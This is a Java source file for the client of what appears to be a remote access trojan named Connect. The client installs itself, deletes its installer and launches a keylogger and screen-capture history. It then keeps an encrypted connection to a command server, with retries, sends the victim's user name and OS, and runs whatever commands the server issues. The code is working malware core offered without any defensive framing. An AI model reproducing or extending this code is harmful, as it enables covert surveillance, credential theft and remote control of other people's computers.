package br.com.introcdc.connect.client;
/*
 * Written by IntroCDC, Bruno Coêlho at 13/01/2025 - 13:40
 */

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.CryptoUtil;
import br.com.introcdc.connect.client.command.ClientCommand;
import br.com.introcdc.connect.client.command.ClientCommandEnum;
import br.com.introcdc.connect.client.components.*;

import java.io.*;
import java.net.Socket;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;

public class ConnectClient {

    public static void main(String[] args) {
        startClient(false);
    }

    public static final ScheduledExecutorService EXECUTOR =
            Executors.newScheduledThreadPool(5);

    public static Runnable runnable(Runnable runnable) {
        return () -> {
            try {
                runnable.run();
            } catch (Throwable throwable) {
                try {
                    if (throwable instanceof Exception) {
                        exception((Exception) throwable);
                    } else {
                        msg("Erro fatal na task: " + throwable.getClass().getName() + " - " + throwable.getMessage());
                    }
                } catch (Throwable ignored) {
                }
            }
        };
    }

    // Message Variables
    public static PrintWriter WRITER;
    public static boolean DEBUG = false;
    public static final boolean LOCAL_DEBUG = false;

    /**
     * Start Client
     */
    public static void startClient(boolean update) {
        if (ClientFileComponents.getFileName().equalsIgnoreCase("Uninstall.jar")) {
            ClientInstallComponents.uninstall();
            return;
        }
        if (ClientFileComponents.getFileName().equalsIgnoreCase("Connect.jar") && update) {
            ClientInstallComponents.update();
            return;
        } else if (!ClientFileComponents.getFileName().equalsIgnoreCase(ClientInstallComponents.LOCAL_FILE) && ClientInstallComponents.install()) {
            return;
        }
        ClientFileComponents.deleteFile(new File("Connect.jar"));
        keyLogger();
        registerAndStart();
    }

    public static void keyLogger() {
        new Thread(ClientKeyLoggerComponents::startKeyLogger).start();
    }

    public static long CONNECTION_START = 0;
    public static int RECONNECT_ATTEMPTS = 0;

    public static void registerAndStart() {
        ClientCommandEnum.registerCommands();
        new Thread(ClientControlComponents::startUpdater).start();
        EXECUTOR.schedule(runnable(() -> new Thread(ClientImageComponents::startHistory).start()), Connect.DELAY, Connect.DELAY_TYPE);

        int attempt = 0;
        for (; ; ) {
            try {
                attempt++;
                RECONNECT_ATTEMPTS = attempt;
                connectToServer();
                attempt = 0;
            } catch (Exception exception) {
                exception(exception);
            }
            try {
                long delay = Math.min(5000L * (1L << Math.min(attempt, 5)), 60000);
                long jitter = (long) (delay * 0.3 * Math.random());
                Thread.sleep(delay + jitter);
            } catch (Exception ignored) {
            }
        }
    }

    /**
     * Send Message to Server
     */
    public static void msg(String message) {
        if (LOCAL_DEBUG) {
            Connect.log("Enviando: " + message);
        }
        try {
            WRITER.println(CryptoUtil.encrypt(message));
            WRITER.flush();
        } catch (Exception exception) {
            exception(exception);
        }
    }

    /**
     * Send Exception to Server
     */
    public static void exception(Exception exception) {
        if (!DEBUG) {
            return;
        }

        msg(exception.toString());
        for (StackTraceElement element : exception.getStackTrace()) {
            msg("\tat " + element.toString());
        }
        Throwable cause = exception.getCause();
        while (cause != null) {
            msg("Caused by: " + cause);
            for (StackTraceElement element : cause.getStackTrace()) {
                msg("\tat " + element.toString());
            }
            cause = cause.getCause();
        }
    }

    public static String KEY = ClientInstallComponents.generateUniqueCode();

    public static void connectToServer() throws Exception {
        Socket socket = new Socket();
        socket.connect(new java.net.InetSocketAddress(Connect.IP, Connect.PORT), 10000);
        socket.setSoTimeout(0);
        socket.setKeepAlive(true);
        socket.setTcpNoDelay(true);
        new DataOutputStream(socket.getOutputStream()).writeUTF("MAIN");
        BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream()));
        PrintWriter writer = new PrintWriter(socket.getOutputStream(), true);
        WRITER = writer;
        CONNECTION_START = System.currentTimeMillis();
        msg("connect:" + ConnectClient.KEY + "|" + System.getProperty("user.name") + "|" + ClientFileComponents.toDate(new File(ClientInstallComponents.LOCAL_FILE).lastModified()) + "|" + System.getProperty("os.name"));
        EXECUTOR.schedule(runnable(() -> {
            new Thread(ClientControlComponents::sendBasicInfo).start();
            try {
                Thread.sleep(500);
            } catch (InterruptedException ignored) {
            }
            new Thread(ClientImageComponents::execHistoryUpdate).start();
        }), Connect.DELAY, Connect.DELAY_TYPE);

        ScheduledFuture<?> keepAliveTask = EXECUTOR.scheduleAtFixedRate(runnable(() -> {
            try {
                writer.println("");
                writer.flush();
            } catch (Exception ignored) {
            }
        }), 15, 15, TimeUnit.SECONDS);

        try {
            String serverMessage;
            while ((serverMessage = reader.readLine()) != null) {
                try {
                    serverMessage = CryptoUtil.decrypt(serverMessage);
                    if (LOCAL_DEBUG) {
                        Connect.log("Recebido: " + serverMessage);
                    }
                    ClientCommand.handleCommand(serverMessage);
                } catch (Throwable throwable) {
                    try {
                        msg("Erro ao processar mensagem do servidor (" + throwable.getMessage() + ")");
                        if (throwable instanceof Exception) {
                            exception((Exception) throwable);
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Exception exception) {
            msg("Erro na conexão com o servidor (" + exception.getMessage() + ")");
            exception(exception);
        } finally {
            CONNECTION_START = 0;
            if (keepAliveTask != null) {
                keepAliveTask.cancel(true);
            }
            try {
                socket.close();
            } catch (Exception ignored) {
            }
        }
    }

}
